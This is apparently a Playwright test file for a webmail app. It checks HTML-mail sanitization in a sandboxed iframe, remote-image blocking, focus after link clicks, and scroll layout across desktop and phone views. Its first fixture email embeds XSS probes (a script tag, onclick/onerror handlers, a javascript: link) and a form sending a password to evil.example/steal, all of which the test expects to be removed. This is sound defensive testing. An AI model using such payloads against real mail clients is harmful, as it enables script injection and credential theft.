import { deflateSync } from 'node:zlib';
import type { Page } from '@playwright/test';
import {
  admin,
  blockExternalRequests,
  connectLocalBridgeMailAccount,
  expect,
  hoursAgo,
  post,
  setPreferences,
  test,
} from './instance';

test.use({ preSeedAdmin: true });

// A 3x2 PNG, so the test can tell the inline logo really loaded.
const logoPNG =
  'iVBORw0KGgoAAAANSUhEUgAAAAMAAAACCAYAAACddGYaAAAAEUlEQVR4nGPgqrD5D8MMyBwAf8cKbzF43gsAAAAASUVORK5CYII=';

function newsletter(): string {
  return [
    'From: Samira Chen <samira@studio.example>',
    'To: alice@example.test',
    'Subject: Trail newsletter',
    'Date: Mon, 30 Nov 2026 12:00:00 +0000',
    'Message-ID: <trail-newsletter@studio.example>',
    'MIME-Version: 1.0',
    'Content-Type: multipart/related; boundary="rel"',
    '',
    '--rel',
    'Content-Type: multipart/alternative; boundary="alt"',
    '',
    '--alt',
    'Content-Type: text/plain; charset=utf-8',
    '',
    'Plain trail newsletter.',
    '--alt',
    'Content-Type: text/html; charset=utf-8',
    '',
    '<html><head><style>h1{color:rgb(10, 120, 60)}</style></head><body>' +
      '<h1>Trail news</h1>' +
      '<p id="greeting" onclick="parent.document.title=\'clicked\'">Hello from the ridge.</p>' +
      "<script>parent.document.title='pwned'</script>" +
      '<img src="x" onerror="parent.document.title=\'onerror\'">' +
      '<img src="cid:logo@studio.example" alt="Studio logo">' +
      '<img src="https://tracker.example/pixel.gif" alt="">' +
      '<a href="https://example.com/trail">Read the full story</a>' +
      '<a href="javascript:parent.document.title=\'link\'">Bad link</a>' +
      '<form action="https://evil.example/steal"><input name="password"></form>' +
      '</body></html>',
    '--alt--',
    '--rel',
    'Content-Type: image/png',
    'Content-ID: <logo@studio.example>',
    'Content-Disposition: inline; filename="logo.png"',
    'Content-Transfer-Encoding: base64',
    '',
    logoPNG,
    '--rel--',
    '',
  ].join('\r\n');
}

// Each script in the message would set the app's title to one of these.
const scriptTitles = /pwned|clicked|onerror|link/;

test('shows HTML mail sanitized in a sandboxed frame with inline images and remote content blocked', async ({
  page,
  context,
  origin,
  fakeMail,
}) => {
  await post(context, origin, '/auth/setup', admin);
  await fakeMail.deliverMessage({ subject: 'Trail newsletter', body: '', raw: newsletter() });
  const account = await connectLocalBridgeMailAccount(context, origin, fakeMail, { name: 'Personal' });

  const remoteRequests = await blockExternalRequests(context, origin);

  // Sync now and wait for the message to be stored, so the list loads with it.
  await post(context, origin, `/mail/accounts/${account.id}/sync`);
  await expect
    .poll(async () => {
      const response = await context.request.get(origin + '/api/v1/mail/messages');
      const page = (await response.json()) as { items?: { subject: string }[] };
      return (page.items ?? []).map((message) => message.subject);
    })
    .toContain('Trail newsletter');

  await page.goto('/mail');
  const readingPane = page.getByTestId('mail-reading-pane');
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /Trail newsletter/ }).click();

  const frameElement = readingPane.getByTestId('mail-html-frame');
  await expect(frameElement).toBeVisible();
  await expect(frameElement).toHaveAttribute('sandbox', 'allow-same-origin allow-popups allow-popups-to-escape-sandbox');
  await expect(frameElement).toHaveAttribute('referrerpolicy', 'no-referrer');
  await expect(frameElement).toHaveAttribute('allow', '');
  await expect(readingPane.getByTestId('mail-remote-blocked')).toContainText('Remote images blocked to protect your privacy.');
  await expect(readingPane.getByTestId('mail-always-load-images')).toHaveText('Always load from this sender');
  await expect(readingPane.getByTestId('mail-always-load-images')).toHaveAttribute(
    'title',
    'Always load images from samira@studio.example',
  );
  await expect(readingPane.getByTestId('mail-html-cutoff-notice')).toHaveCount(0);

  const frame = page.frameLocator('[data-testid=mail-html-frame]');
  await expect(frame.getByRole('heading', { name: 'Trail news' })).toHaveCSS('color', 'rgb(10, 120, 60)');
  await expect(frame.locator('#greeting')).toHaveText('Hello from the ridge.');

  // Nothing that could run script survives, and clicking does nothing.
  await expect(frame.locator('script, form, input, [onclick], [onerror]')).toHaveCount(0);
  await frame.locator('#greeting').click();
  await expect(page).not.toHaveTitle(scriptTitles);

  // The cid: logo arrives as a data: URL and really decodes.
  const logo = frame.getByRole('img', { name: 'Studio logo' });
  await expect(logo).toHaveAttribute('src', /^data:image\/png;base64,/);
  await expect.poll(() => logo.evaluate((img: HTMLImageElement) => img.naturalWidth)).toBe(3);

  // The tracking pixel's URL never reaches the document.
  await expect(frame.locator('img[src*="tracker.example"]')).toHaveCount(0);

  // Links open in a new tab with no referrer; javascript: links lose their href.
  const link = frame.getByRole('link', { name: 'Read the full story' });
  await expect(link).toHaveAttribute('href', 'https://example.com/trail');
  await expect(link).toHaveAttribute('target', '_blank');
  await expect(link).toHaveAttribute('rel', 'noopener noreferrer');
  await expect(frame.getByText('Bad link')).toBeVisible();
  await expect(frame.locator('a[href^="javascript"]')).toHaveCount(0);

  await expect(page).not.toHaveTitle(scriptTitles);
  expect(remoteRequests).toEqual([]);
});

function makeHTMLMessage({
  subject,
  messageID,
  inReplyTo,
  references,
  date,
  htmlBody,
  plainBody = 'Plain fallback body.',
  attachmentNames = [],
}: {
  subject: string;
  messageID: string;
  inReplyTo?: string;
  references?: string;
  date: string;
  htmlBody: string;
  plainBody?: string;
  attachmentNames?: string[];
}): string {
  const hasAttachments = attachmentNames.length > 0;
  const headers = [
    'From: Samira Chen <samira@studio.example>',
    'To: alice@example.test',
    `Subject: ${subject}`,
    `Date: ${new Date(date).toUTCString()}`,
    `Message-ID: ${messageID}`,
    ...(inReplyTo ? [`In-Reply-To: ${inReplyTo}`] : []),
    ...(references ? [`References: ${references}`] : []),
    'MIME-Version: 1.0',
    hasAttachments
      ? 'Content-Type: multipart/mixed; boundary="mix"'
      : 'Content-Type: multipart/alternative; boundary="alt"',
  ];
  const altParts = [
    '--alt',
    'Content-Type: text/plain; charset=utf-8',
    '',
    plainBody,
    '--alt',
    'Content-Type: text/html; charset=utf-8',
    '',
    `<html><body>${htmlBody}</body></html>`,
    '--alt--',
  ];
  if (!hasAttachments) {
    return [...headers, '', ...altParts, ''].join('\r\n');
  }
  const attachmentParts = attachmentNames.flatMap((name) => [
    '--mix',
    `Content-Type: text/plain; charset=utf-8; name="${name}"`,
    `Content-Disposition: attachment; filename="${name}"`,
    '',
    `Attachment contents for ${name}.`,
  ]);
  return [
    ...headers,
    '',
    '--mix',
    'Content-Type: multipart/alternative; boundary="alt"',
    '',
    ...altParts,
    ...attachmentParts,
    '--mix--',
    '',
  ].join('\r\n');
}

function longParagraphs(label: string, count: number): string {
  return Array.from(
    { length: count },
    (_, i) =>
      `<p>${label} paragraph ${i + 1}: Long HTML email content to guarantee the inner frame overflows vertically across viewports.</p>`,
  ).join('');
}

async function waitForSubjects(
  context: Parameters<typeof post>[0],
  origin: string,
  accountID: string,
  subjects: string[],
) {
  await post(context, origin, `/mail/accounts/${accountID}/sync`);
  await expect
    .poll(async () => {
      const response = await context.request.get(origin + '/api/v1/mail/messages');
      const data = (await response.json()) as { items?: { subject: string }[] };
      const got = new Set((data.items ?? []).map((message) => message.subject));
      return subjects.every((subject) => got.has(subject));
    })
    .toBe(true);
}

async function openMailWithConfig(
  page: Page,
  context: Parameters<typeof setPreferences>[0],
  origin: string,
  {
    viewport,
    preferences,
  }: {
    viewport?: { width: number; height: number };
    preferences?: Record<string, unknown>;
  },
) {
  // Unload the active Mail document before changing preferences or viewport.
  // Otherwise, SSE preference updates (for example toggling
  // `mail_conversation_grouping` while a phone message view `?view=message` is
  // open, which closes the reader and calls `router.history.back()`) or
  // responsive phone-screen history transitions can run concurrently with
  // Chromium's cross-document reload and cancel it.
  if (page.url() !== 'about:blank') {
    await page.goto('about:blank');
  }
  if (preferences) {
    await setPreferences(context, origin, preferences);
  }
  if (viewport) {
    await page.setViewportSize(viewport);
  }
  await page.goto('/mail');
}

function createSolidPNG(width: number, height: number): Buffer {
  const crcTable = new Uint32Array(256);
  for (let n = 0; n < 256; n++) {
    let c = n;
    for (let k = 0; k < 8; k++) c = (c & 1) ? (0xedb88320 ^ (c >>> 1)) : (c >>> 1);
    crcTable[n] = c >>> 0;
  }
  const crc32 = (buf: Buffer) => {
    let c = 0xffffffff;
    for (const byte of buf) c = crcTable[(c ^ byte) & 0xff]! ^ (c >>> 8);
    return (c ^ 0xffffffff) >>> 0;
  };
  const chunk = (type: string, data: Buffer) => {
    const len = Buffer.alloc(4);
    len.writeUInt32BE(data.length, 0);
    const kind = Buffer.from(type, 'ascii');
    const crc = Buffer.alloc(4);
    crc.writeUInt32BE(crc32(Buffer.concat([kind, data])), 0);
    return Buffer.concat([len, kind, data, crc]);
  };
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(width, 0);
  ihdr.writeUInt32BE(height, 4);
  ihdr[8] = 8; // 8-bit
  ihdr[9] = 2; // RGB
  const rowSize = 1 + width * 3;
  const raw = Buffer.alloc(rowSize * height);
  for (let y = 0; y < height; y++) {
    const offset = y * rowSize;
    raw[offset] = 0; // filter none
    for (let x = 0; x < width; x++) {
      raw[offset + 1 + x * 3] = 48;
      raw[offset + 2 + x * 3] = 120;
      raw[offset + 3 + x * 3] = 210;
    }
  }
  const sig = Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]);
  return Buffer.concat([sig, chunk('IHDR', ihdr), chunk('IDAT', deflateSync(raw)), chunk('IEND', Buffer.alloc(0))]);
}

async function expectSingleScrollAutoSizedHTML(
  page: Page,
  {
    lastLineSelector,
    expectOverflowScroll = true,
  }: {
    lastLineSelector?: string;
    expectOverflowScroll?: boolean;
  } = {},
) {
  const readingPane = page.getByTestId('mail-reading-pane');
  const frameEl = readingPane.getByTestId('mail-html-frame').first();
  await expect(frameEl).toBeVisible();
  await expect(readingPane.getByTestId('mail-html-stage').first()).toHaveAttribute('data-measured', 'true');
  await expect(readingPane.getByTestId('mail-html-cutoff-notice')).toHaveCount(0);

  await expect
    .poll(async () =>
      page.evaluate(() => {
        const doc = document.documentElement;
        const body = document.querySelector<HTMLElement>('.mail-reader-body');
        const iframes = [...document.querySelectorAll<HTMLIFrameElement>('[data-testid="mail-html-frame"]')];
        const frameStats = iframes.map((iframe) => {
          const fdoc = iframe.contentDocument;
          const fdocEl = fdoc?.documentElement;
          const overflowY = fdocEl ? fdocEl.scrollHeight - fdocEl.clientHeight : Number.POSITIVE_INFINITY;
          const computedOverflowY = fdocEl ? getComputedStyle(fdocEl).overflowY : '';
          return {
            height: Math.round(iframe.getBoundingClientRect().height),
            overflowY,
            noInnerScroll: overflowY <= 2 && computedOverflowY === 'hidden',
          };
        });
        return {
          docFitsY: doc.scrollHeight - doc.clientHeight <= 1,
          docOverflowX: doc.scrollWidth - doc.clientWidth,
          bodyOverflowX: body ? body.scrollWidth - body.clientWidth : Number.POSITIVE_INFINITY,
          bodyScrolls: Boolean(body && body.scrollHeight > body.clientHeight + 20),
          allNoInnerScroll: frameStats.length > 0 && frameStats.every((s) => s.noInnerScroll && s.height >= 64),
          frameStats,
        };
      }),
    )
    .toMatchObject({
      docFitsY: true,
      docOverflowX: 0,
      bodyOverflowX: 0,
      allNoInnerScroll: true,
      ...(expectOverflowScroll ? { bodyScrolls: true } : {}),
    });

  if (expectOverflowScroll) {
    // Verify the subject and sender header scroll out of view as .mail-reader-body
    // scrolls down, and return when scrolling back to the top.
    const scrollCheck = await page.evaluate(() => {
      const body = document.querySelector<HTMLElement>('.mail-reader-body');
      const subject = document.querySelector<HTMLElement>('.mail-message-subject');
      if (!body || !subject) return null;
      body.scrollTop = 0;
      const bodyRect = body.getBoundingClientRect();
      const topBefore = subject.getBoundingClientRect().top;
      const visibleAtTop = topBefore >= bodyRect.top - 2 && topBefore < bodyRect.bottom;

      body.scrollTop = body.scrollHeight;
      const bottomAfterScroll = subject.getBoundingClientRect().bottom;
      const scrolledOut = bottomAfterScroll <= bodyRect.top + 2;

      body.scrollTop = 0;
      const topRestored = subject.getBoundingClientRect().top;
      const backAtTop = Math.abs(topRestored - topBefore) <= 2;
      return { visibleAtTop, scrolledOut, backAtTop };
    });
    expect(scrollCheck).toEqual({ visibleAtTop: true, scrolledOut: true, backAtTop: true });
  }

  if (lastLineSelector) {
    // Scroll .mail-reader-body to reach the last line inside the iframe and
    // assert it is genuinely reachable within both the stage and the reading
    // pane with zero cutoff (even when attachments sit below the frame).
    await expect
      .poll(async () =>
        page.evaluate((sel) => {
          const body = document.querySelector<HTMLElement>('.mail-reader-body');
          const stages = [...document.querySelectorAll<HTMLElement>('[data-testid="mail-html-stage"]')];
          const iframes = [...document.querySelectorAll<HTMLIFrameElement>('[data-testid="mail-html-frame"]')];
          if (!body || stages.length === 0 || iframes.length === 0) return { found: false };
          for (let i = 0; i < iframes.length; i++) {
            const iframe = iframes[i]!;
            const stage = stages[i]!;
            const target = iframe.contentDocument?.querySelector<HTMLElement>(sel);
            if (!target) continue;
            const scale = Number.parseFloat(stage.dataset.scale || '1') || 1;
            const iframeRect0 = iframe.getBoundingClientRect();
            const bodyRect0 = body.getBoundingClientRect();
            const targetRect0 = target.getBoundingClientRect();
            const targetBottomInScroll =
              body.scrollTop + (iframeRect0.top - bodyRect0.top) + targetRect0.bottom * scale;
            const desiredScrollTop = Math.max(0, targetBottomInScroll - body.clientHeight + 24);
            body.scrollTop = desiredScrollTop;

            const bodyRect = body.getBoundingClientRect();
            const iframeRect = iframe.getBoundingClientRect();
            const stageRect = stage.getBoundingClientRect();
            const targetRect = target.getBoundingClientRect();
            const visualTop = iframeRect.top + targetRect.top * scale;
            const visualBottom = iframeRect.top + targetRect.bottom * scale;
            return {
              found: true,
              withinStage: visualBottom <= stageRect.bottom + 2,
              withinPane: visualTop >= bodyRect.top - 2 && visualBottom <= bodyRect.bottom + 2,
              visualTop: Math.round(visualTop),
              visualBottom: Math.round(visualBottom),
              stageBottom: Math.round(stageRect.bottom),
              paneBottom: Math.round(bodyRect.bottom),
            };
          }
          return { found: false };
        }, lastLineSelector),
      )
      .toMatchObject({ found: true, withinStage: true, withinPane: true });
  }
}

test('reclaims focus after HTML iframe link click so shortcuts work while keeping text selection and list arrow guards', async ({
  page,
  context,
  origin,
  fakeMail,
}) => {
  await post(context, origin, '/auth/setup', admin);
  await setPreferences(context, origin, { mail_mark_read_delay: 'manual', mail_layout: 'right_split' });

  const messages = [
    { subject: 'Alpha HTML link', id: '<alpha-link@studio.example>', date: hoursAgo(1) },
    { subject: 'Beta HTML link', id: '<beta-link@studio.example>', date: hoursAgo(2) },
    { subject: 'Gamma HTML link', id: '<gamma-link@studio.example>', date: hoursAgo(3) },
    { subject: 'Delta HTML link', id: '<delta-link@studio.example>', date: hoursAgo(4) },
    { subject: 'Epsilon HTML link', id: '<epsilon-link@studio.example>', date: hoursAgo(5) },
  ];
  for (const msg of messages) {
    await fakeMail.deliverMessage({
      subject: msg.subject,
      body: '',
      date: msg.date,
      raw: makeHTMLMessage({
        subject: msg.subject,
        messageID: msg.id,
        date: msg.date,
        htmlBody:
          `<h1>${msg.subject}</h1>` +
          `<p id="copy-target">Selectable text in ${msg.subject}.</p>` +
          `<p><a href="${origin}/healthz">Open trail link</a></p>`,
      }),
    });
  }

  const account = await connectLocalBridgeMailAccount(context, origin, fakeMail, { name: 'Personal' });
  await waitForSubjects(
    context,
    origin,
    account.id,
    messages.map((m) => m.subject),
  );

  await page.goto('/mail');
  const listPane = page.getByTestId('mail-list-pane');
  const readingPane = page.getByTestId('mail-reading-pane');
  const rows = listPane.locator('.mail-message-row');
  await expect(rows).toHaveCount(5);

  await listPane.getByRole('button', { name: /Alpha HTML link/ }).click();
  const frameEl = readingPane.getByTestId('mail-html-frame');
  await expect(frameEl).toBeVisible();
  await expect(frameEl).toHaveAttribute('sandbox', 'allow-same-origin allow-popups allow-popups-to-escape-sandbox');
  await expect(frameEl).toHaveAttribute('referrerpolicy', 'no-referrer');
  await expect(frameEl).toHaveAttribute('allow', '');

  const frame = page.frameLocator('[data-testid=mail-html-frame]');
  await expect(frame.locator('#copy-target')).toBeVisible();

  // Clicking plain text inside the email body while the tab stays visible keeps
  // focus on the iframe so selecting/copying text continues to work normally.
  await frame.locator('#copy-target').click();
  await expect
    .poll(() => page.evaluate(() => document.activeElement?.getAttribute('data-testid') ?? null))
    .toBe('mail-html-frame');

  // Clicking a link opens a new tab; closing it and returning to Outpost must
  // blur the iframe and focus a non-text container inside the reading pane.
  // Headless Chromium keeps background Playwright pages `visible` and omits
  // real tab-switch visibility/focus notifications on `bringToFront()`, so
  // dispatch the returning event after closing the popup.
  async function clickFrameLinkAndReturn(via: 'visibilitychange' | 'focus' = 'visibilitychange') {
    const [popup] = await Promise.all([
      context.waitForEvent('page'),
      frame.getByRole('link', { name: 'Open trail link' }).click(),
    ]);
    await popup.waitForLoadState('domcontentloaded');
    await popup.close();
    await page.bringToFront();
    await page.evaluate((eventKind) => {
      if (eventKind === 'visibilitychange') {
        document.dispatchEvent(new Event('visibilitychange'));
      } else {
        window.dispatchEvent(new Event('focus'));
      }
    }, via);
  }

  await clickFrameLinkAndReturn('visibilitychange');

  await expect
    .poll(() =>
      page.evaluate(() => ({
        tag: document.activeElement?.tagName ?? null,
        testid: document.activeElement?.getAttribute('data-testid') ?? null,
        inReadingPane: Boolean(document.activeElement?.closest('.mail-reading-pane')),
      })),
    )
    .toEqual({
      tag: 'SECTION',
      testid: 'mail-reading-pane',
      inReadingPane: true,
    });

  // Reading-pane list arrow guard stays intact: ArrowDown from the reading pane
  // container must not jump the message list selection.
  await page.keyboard.press('ArrowDown');
  await expect(readingPane.getByRole('heading', { name: 'Alpha HTML link', exact: true })).toBeVisible();

  // Single-key shortcuts work immediately without clicking back into the app.
  await page.keyboard.press('?');
  const shortcutGuide = page.getByTestId('shortcut-guide');
  await expect(shortcutGuide).toBeVisible();
  await expect(shortcutGuide).toBeFocused();
  await page.keyboard.press('?');
  await expect(shortcutGuide).toHaveCount(0);

  await page.keyboard.press('j');
  await expect(readingPane.getByRole('heading', { name: 'Beta HTML link', exact: true })).toBeVisible();

  await page.keyboard.press('k');
  await expect(readingPane.getByRole('heading', { name: 'Alpha HTML link', exact: true })).toBeVisible();

  // Link click -> return via window focus -> `e` archives immediately.
  await expect(frame.getByRole('link', { name: 'Open trail link' })).toBeVisible();
  await clickFrameLinkAndReturn('focus');
  await page.keyboard.press('e');
  await expect(rows).toHaveCount(4);
  await expect(listPane.getByRole('button', { name: /Alpha HTML link/ })).toHaveCount(0);

  // Link click -> return via visibilitychange -> `#` trashes immediately.
  await expect(readingPane.getByRole('heading', { name: 'Beta HTML link', exact: true })).toBeVisible();
  await expect(frame.getByRole('link', { name: 'Open trail link' })).toBeVisible();
  await clickFrameLinkAndReturn('visibilitychange');
  await page.keyboard.press('#');
  await expect(rows).toHaveCount(3);
  await expect(listPane.getByRole('button', { name: /Beta HTML link/ })).toHaveCount(0);

  // Link click -> return via window focus -> `Delete` trashes immediately.
  await expect(readingPane.getByRole('heading', { name: 'Gamma HTML link', exact: true })).toBeVisible();
  await expect(frame.getByRole('link', { name: 'Open trail link' })).toBeVisible();
  await clickFrameLinkAndReturn('focus');
  await page.keyboard.press('Delete');
  await expect(rows).toHaveCount(2);
  await expect(listPane.getByRole('button', { name: /Gamma HTML link/ })).toHaveCount(0);

  // Link click -> return via visibilitychange -> `Backspace` trashes immediately.
  await expect(readingPane.getByRole('heading', { name: 'Delta HTML link', exact: true })).toBeVisible();
  await expect(frame.getByRole('link', { name: 'Open trail link' })).toBeVisible();
  await clickFrameLinkAndReturn('visibilitychange');
  await page.keyboard.press('Backspace');
  await expect(rows).toHaveCount(1);
  await expect(listPane.getByRole('button', { name: /Delta HTML link/ })).toHaveCount(0);
});

test('scrolls front matter out of view with single reading-pane scroll across layouts and phone', async ({
  page,
  context,
  origin,
  fakeMail,
}) => {
  await post(context, origin, '/auth/setup', admin);
  await setPreferences(context, origin, {
    mail_mark_read_delay: 'manual',
    mail_layout: 'right_split',
    mail_conversation_grouping: true,
  });

  await fakeMail.deliverMessage({
    subject: 'Long Q2 HTML Newsletter',
    body: '',
    date: hoursAgo(1),
    raw: makeHTMLMessage({
      subject: 'Long Q2 HTML Newsletter',
      messageID: '<long-single-html@studio.example>',
      date: hoursAgo(1),
      htmlBody:
        '<h1>Long Q2 HTML Newsletter</h1>' +
        '<img src="https://tracker.example/banner.png" alt="">' +
        longParagraphs('Single message', 50) +
        '<p id="single-last-line">FINAL_NEWSLETTER_LINE</p>',
    }),
  });

  await fakeMail.deliverMessage({
    subject: 'HTML With Attachments',
    body: '',
    date: hoursAgo(2),
    raw: makeHTMLMessage({
      subject: 'HTML With Attachments',
      messageID: '<long-single-html-attachments@studio.example>',
      date: hoursAgo(2),
      htmlBody:
        '<h1>HTML With Attachments</h1>' +
        '<img src="https://tracker.example/attach-banner.png" alt="">' +
        longParagraphs('Attached message', 30) +
        '<p id="attached-last-line">FINAL_ATTACHED_LINE</p>',
      attachmentNames: [
        'report-1.txt',
        'report-2.txt',
        'report-3.txt',
        'report-4.txt',
        'report-5.txt',
        'report-6.txt',
      ],
    }),
  });

  const account = await connectLocalBridgeMailAccount(context, origin, fakeMail, { name: 'Personal' });
  await waitForSubjects(context, origin, account.id, ['Long Q2 HTML Newsletter', 'HTML With Attachments']);

  // Desktop right_split (1440x900) with Master Key and compact 1-line remote-images notice.
  await openMailWithConfig(page, context, origin, { viewport: { width: 1440, height: 900 } });
  await expect(page.getByTestId('master-key-notice')).toBeVisible();
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /Long Q2 HTML Newsletter/ }).click();
  await expect(page.getByTestId('mail-remote-notice')).toBeVisible();
  await expectSingleScrollAutoSizedHTML(page, { lastLineSelector: '#single-last-line' });

  // Compact remote-images notice stays on a single horizontal row on desktop.
  const desktopNoticeOneLine = await page.evaluate(() => {
    const notice = document.querySelector<HTMLElement>('[data-testid="mail-remote-notice"]');
    const status = document.querySelector<HTMLElement>('[data-testid="mail-remote-blocked"]');
    const loadBtn = document.querySelector<HTMLElement>('[data-testid="mail-load-images"]');
    const alwaysBtn = document.querySelector<HTMLElement>('[data-testid="mail-always-load-images"]');
    if (!notice || !status || !loadBtn || !alwaysBtn) return false;
    const ys = [status, loadBtn, alwaysBtn].map((el) => {
      const r = el.getBoundingClientRect();
      return r.top + r.height / 2;
    });
    return Math.max(...ys) - Math.min(...ys) <= 8 && notice.getBoundingClientRect().height <= 46;
  });
  expect(desktopNoticeOneLine).toBe(true);

  // Desktop right_split (1280x800).
  await page.setViewportSize({ width: 1280, height: 800 });
  await expectSingleScrollAutoSizedHTML(page, { lastLineSelector: '#single-last-line' });

  // Desktop bottom_split (1440x900).
  await openMailWithConfig(page, context, origin, {
    viewport: { width: 1440, height: 900 },
    preferences: { mail_layout: 'bottom_split' },
  });
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /Long Q2 HTML Newsletter/ }).click();
  await expectSingleScrollAutoSizedHTML(page, { lastLineSelector: '#single-last-line' });

  // Desktop full pane (`list` layout, 1440x900).
  await openMailWithConfig(page, context, origin, {
    preferences: { mail_layout: 'list' },
  });
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /Long Q2 HTML Newsletter/ }).click();
  await expectSingleScrollAutoSizedHTML(page, { lastLineSelector: '#single-last-line' });

  // Flat single-message view (`mail_conversation_grouping: false`, desktop right_split).
  await openMailWithConfig(page, context, origin, {
    preferences: { mail_layout: 'right_split', mail_conversation_grouping: false },
  });
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /Long Q2 HTML Newsletter/ }).click();
  await expectSingleScrollAutoSizedHTML(page, { lastLineSelector: '#single-last-line' });

  // Phone 390x844 (flat single-message view: back row and bottom bar stay pinned while front matter scrolls).
  await openMailWithConfig(page, context, origin, {
    viewport: { width: 390, height: 844 },
  });
  await expect(page.getByTestId('master-key-notice')).toBeVisible();
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /Long Q2 HTML Newsletter/ }).click();
  await expect(page.getByTestId('mail-remote-notice')).toBeVisible();
  await expect(page.getByTestId('mail-load-images')).toBeVisible();
  await expect(page.getByTestId('mail-always-load-images')).toBeVisible();
  await expectSingleScrollAutoSizedHTML(page, { lastLineSelector: '#single-last-line' });
  const phoneBarBox = (await page.getByTestId('mail-reading-pane').getByTestId('mail-thread-bar').boundingBox())!;
  expect(phoneBarBox.y + phoneBarBox.height).toBeLessThanOrEqual(845);

  // Phone 390x844 (1-message conversation view with Master Key + remote-images banners).
  await openMailWithConfig(page, context, origin, {
    preferences: { mail_conversation_grouping: true },
  });
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /Long Q2 HTML Newsletter/ }).click();
  await expect(page.getByTestId('mail-remote-notice')).toBeVisible();
  await expectSingleScrollAutoSizedHTML(page, { lastLineSelector: '#single-last-line' });

  // Short desktop viewport (1024x480) and phone (390x844) with Master Key,
  // remote-images notice, and 6 attachments: the full HTML body + attachments
  // remain reachable through single-pane scroll with zero document overflow.
  for (const viewport of [
    { width: 1024, height: 480 },
    { width: 390, height: 844 },
  ]) {
    await openMailWithConfig(page, context, origin, {
      viewport,
      preferences: { mail_layout: 'list', mail_conversation_grouping: true },
    });
    await page.getByTestId('mail-list-pane').getByRole('button', { name: /HTML With Attachments/ }).click();
    await expect(page.getByTestId('mail-attachments')).toBeVisible();
    await expectSingleScrollAutoSizedHTML(page, { lastLineSelector: '#attached-last-line' });
  }
});

test('auto-sizes multi-message HTML conversations with zero nested scrollbars and preserves expand/collapse controls', async ({
  page,
  context,
  origin,
  fakeMail,
}) => {
  await post(context, origin, '/auth/setup', admin);
  await setPreferences(context, origin, {
    mail_mark_read_delay: 'manual',
    mail_layout: 'right_split',
    mail_conversation_grouping: true,
  });

  const threadMessages = [
    {
      subject: 'HTML Thread Bounds',
      id: '<conv-html-1@studio.example>',
      date: hoursAgo(3),
      htmlBody:
        '<h1>First reply</h1><img src="https://tracker.example/1.png" alt="">' +
        longParagraphs('Message 1', 25) +
        '<p id="conv-msg-1-end">OLDEST_MESSAGE_LAST_LINE</p>',
    },
    {
      subject: 'Re: HTML Thread Bounds',
      id: '<conv-html-2@studio.example>',
      inReplyTo: '<conv-html-1@studio.example>',
      references: '<conv-html-1@studio.example>',
      date: hoursAgo(2),
      htmlBody:
        '<h1>Second reply</h1><img src="https://tracker.example/2.png" alt="">' +
        longParagraphs('Message 2', 25) +
        '<p id="conv-msg-2-end">MIDDLE_MESSAGE_LAST_LINE</p>',
    },
    {
      subject: 'Re: HTML Thread Bounds',
      id: '<conv-html-3@studio.example>',
      inReplyTo: '<conv-html-2@studio.example>',
      references: '<conv-html-1@studio.example> <conv-html-2@studio.example>',
      date: hoursAgo(1),
      htmlBody:
        '<h1>Third reply</h1><img src="https://tracker.example/3.png" alt="">' +
        longParagraphs('Message 3', 25) +
        '<p id="conv-msg-3-end">NEWEST_MESSAGE_LAST_LINE</p>',
    },
  ];
  for (const msg of threadMessages) {
    await fakeMail.deliverMessage({
      subject: msg.subject,
      body: '',
      date: msg.date,
      raw: makeHTMLMessage({
        subject: msg.subject,
        messageID: msg.id,
        inReplyTo: msg.inReplyTo,
        references: msg.references,
        date: msg.date,
        htmlBody: msg.htmlBody,
      }),
    });
  }

  const account = await connectLocalBridgeMailAccount(context, origin, fakeMail, { name: 'Personal' });
  await waitForSubjects(context, origin, account.id, ['HTML Thread Bounds', 'Re: HTML Thread Bounds']);

  async function expectMultiConversationSingleScroll() {
    const readingPane = page.getByTestId('mail-reading-pane');
    const frames = readingPane.getByTestId('mail-html-frame');
    await expect(frames).toHaveCount(3);
    for (let i = 0; i < 3; i += 1) {
      await expect(frames.nth(i)).toBeVisible();
    }
    await expectSingleScrollAutoSizedHTML(page, { lastLineSelector: '#conv-msg-1-end' });
  }

  // Desktop right_split (1440x900) + individual expand/collapse and Collapse all / Expand all checks.
  await openMailWithConfig(page, context, origin, { viewport: { width: 1440, height: 900 } });
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /HTML Thread Bounds/ }).click();
  await expectMultiConversationSingleScroll();

  const readingPane = page.getByTestId('mail-reading-pane');
  const cards = readingPane.locator('details.mail-conversation-message');
  await expect(cards).toHaveCount(3);

  // Clicking an individual message header collapses it (hiding its body and Reply button)
  // and clicking again re-expands and re-measures it.
  await cards.nth(0).locator('summary').click();
  await expect(cards.nth(0)).not.toHaveAttribute('open', /.*/);
  await expect(cards.nth(0).locator('.mail-message-reply')).toHaveCount(0);
  await expect(readingPane.getByTestId('mail-html-frame')).toHaveCount(2);

  await cards.nth(0).locator('summary').click();
  await expect(cards.nth(0)).toHaveAttribute('open', '');
  await expect(cards.nth(0).locator('.mail-message-reply')).toHaveCount(1);
  await expect(readingPane.getByTestId('mail-html-frame')).toHaveCount(3);

  // Collapse all / Expand all controls keep working identically.
  await readingPane.getByRole('button', { name: 'Collapse all' }).click();
  await expect(readingPane.getByTestId('mail-html-frame')).toHaveCount(0);
  await expect(readingPane.locator('.mail-message-reply')).toHaveCount(0);

  await readingPane.getByRole('button', { name: 'Expand all' }).click();
  await expectMultiConversationSingleScroll();

  // Desktop bottom_split (1280x800).
  await openMailWithConfig(page, context, origin, {
    viewport: { width: 1280, height: 800 },
    preferences: { mail_layout: 'bottom_split' },
  });
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /HTML Thread Bounds/ }).click();
  await expectMultiConversationSingleScroll();

  // Desktop full pane (`list`, 1440x900).
  await openMailWithConfig(page, context, origin, {
    viewport: { width: 1440, height: 900 },
    preferences: { mail_layout: 'list' },
  });
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /HTML Thread Bounds/ }).click();
  await expectMultiConversationSingleScroll();

  // Phone 390x844.
  await openMailWithConfig(page, context, origin, {
    viewport: { width: 390, height: 844 },
  });
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /HTML Thread Bounds/ }).click();
  await expectMultiConversationSingleScroll();
});

